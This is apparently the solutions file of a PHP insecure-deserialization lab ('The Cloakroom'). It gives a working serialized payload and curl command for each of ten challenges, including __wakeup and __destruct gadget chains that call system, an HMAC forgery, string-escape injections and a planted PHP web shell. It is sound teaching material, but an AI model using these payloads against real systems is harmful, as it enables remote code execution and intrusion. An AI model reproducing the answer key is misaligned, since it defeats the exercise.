# Solutions · Insecure deserialization (The Cloakroom)

Spoilers. Flags are random for every new container, so this file shows the ticket that gets
each one. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8320`

```bash
B=http://127.0.0.1:8320
t()    { printf '%s' "$1" | base64 | tr -d '\n'; }
hand() { curl -s -G "$B/$1" --data-urlencode "ticket=$2" | sed -n '/class="said"/,/<\/p>/p' | sed 's/<[^>]*>//g'; }
```

`t` writes a ticket: the base64 of what you give it. `hand HOOK TICKET` hands one in and prints
what the attendant says.

| # | Hook | What the code does | The ticket |
|---|------|--------------------|------------|
| 1 | The VIP rail | trusts `vip` | `b:0` becomes `b:1` |
| 2 | The deposit box | `$ticket->pin == $pin` | a PIN that is `true` |
| 3 | Two halves | `stub === counterfoil`, after writing the counterfoil | the counterfoil is a reference to the stub |
| 4 | The label printer | prints the owner | the owner is a `Label` |
| 5 | The receipt book | `Receipt::__destruct()` writes a file | a book called `public/x.php` |
| 6 | The bell | `Bell::__wakeup()` calls a function by name | the tune is `system` |
| 7 | Hangers and brushes | `Hanger::__destruct()` calls `describe()` | a `Hanger` that holds a `Brush` |
| 8 | Signed tickets | checks an HMAC | signed with the sample key |
| 9 | No fur | removes `fur` after `serialize()`, then signs | a name that swallows the start of the coat |
| 10 | The night porter | the same, with a `Porter` | the coat becomes an object |

---

## 1 · The VIP rail

```bash
hand tamper "$(t 'O:6:"Ticket":3:{s:5:"owner";s:5:"guest";s:4:"coat";s:11:"grey duffel";s:3:"vip";b:1;}')"
```

## 2 · The deposit box

```bash
hand types "$(t 'O:6:"Ticket":3:{s:5:"owner";s:5:"guest";s:3:"box";i:7;s:3:"pin";b:1;}')"
```

`true == "483920"` is true: with `==`, a boolean is compared with the other side turned into a
boolean, and any text that is not empty is true.

## 3 · Two halves

```bash
hand reference "$(t 'O:6:"Ticket":3:{s:5:"owner";s:1:"x";s:4:"stub";N;s:11:"counterfoil";R:3;}')"
```

Values are numbered as they are written: the ticket is 1, the owner 2, the stub 3. `R:3;`
makes the counterfoil the same variable as the stub, so the number the attendant writes on
one is on the other.

## 4 · The label printer

```bash
hand tostring "$(t 'O:6:"Ticket":2:{s:5:"owner";O:5:"Label":1:{s:8:"template";s:10:"secret.txt";}s:4:"coat";s:1:"x";}')"
```

## 5 · The receipt book

```bash
hand destruct "$(t 'O:7:"Receipt":2:{s:4:"book";s:12:"public/x.php";s:4:"line";s:26:"<?php system($_GET[0]); ?>";}')"
curl -s -G $B/destruct/public/x.php --data-urlencode '0=cat key-*.txt'
```

The hook answers that this is not one of its tickets. The Receipt was built anyway, and when
the function returns it is destroyed and writes its line.

## 6 · The bell

```bash
hand wakeup "$(t 'O:4:"Bell":3:{s:4:"tune";s:6:"system";s:5:"words";s:13:"cat key-*.txt";s:5:"sound";s:0:"";}')"
```

## 7 · Hangers and brushes

```bash
hand chain "$(t 'O:6:"Hanger":1:{s:5:"holds";O:5:"Brush":2:{s:6:"stroke";s:6:"system";s:5:"cloth";s:13:"cat key-*.txt";}}')"
```

`Hanger::__destruct()` calls `$this->holds->describe()`. The author meant a Coat. A Brush has
a `describe()` too, and it runs `($this->stroke)($this->cloth)`.

## 8 · Signed tickets

```bash
curl -s $B/signed/public/INSTALL.txt
P='O:5:"Stamp":3:{s:3:"ink";s:6:"system";s:4:"text";s:13:"cat key-*.txt";s:4:"mark";s:0:"";}'
hand signed "$(t "$P").$(printf '%s' "$P" | openssl dgst -sha256 -hmac 'hang-it-up-1987' -r | cut -d' ' -f1)"
```

## 9 · No fur

```bash
T=$(curl -s -G $B/filter --data-urlencode 'owner=furfurfurfurfurfurfur' \
      --data-urlencode 'coat=xx";s:4:"coat";s:1:"c";s:3:"vip";b:1;}' | sed -n 's/.*<b>The ticket<\/b>\([^<]*\)<.*/\1/p')
hand filter "$T"
```

What is written, and what is left after the rule:

```
O:6:"Ticket":3:{s:5:"owner";s:21:"furfurfurfurfurfurfur";s:4:"coat";s:38:"xx";s:4:"coat";s:1:"c";s:3:"vip";b:1;}";s:3:"vip";b:0;}
O:6:"Ticket":3:{s:5:"owner";s:21:"";s:4:"coat";s:38:"xx";s:4:"coat";s:1:"c";s:3:"vip";b:1;}";s:3:"vip";b:0;}
```

The owner is still 21 bytes long, so it is now `";s:4:"coat";s:38:"xx`. After it the reader
finds `";`, then a coat that is `c`, then `vip` set to true, then `}`. The rest is ignored.
Seven times fur because 21 is the first multiple of three that covers the 19 bytes between
the two values, with two letters of padding.

## 10 · The night porter

```bash
T=$(curl -s -G $B/manager --data-urlencode 'owner=furfurfurfurfurfurfur' \
      --data-urlencode 'coat=xx";s:4:"coat";O:6:"Porter":2:{s:4:"does";s:6:"system";s:4:"with";s:13:"cat key-*.txt";}}' | sed -n 's/.*<b>The ticket<\/b>\([^<]*\)<.*/\1/p')
hand manager "$T"
```

The same escape, and what lands outside the string is an object. The hook signs the ticket
without reading it. When the signed ticket comes back it is read, the coat is a Porter, and a
Porter does his job when he is destroyed. A longer command changes the length of the coat:
if it goes over 99 bytes, the swallowed part is one byte longer and the padding changes.
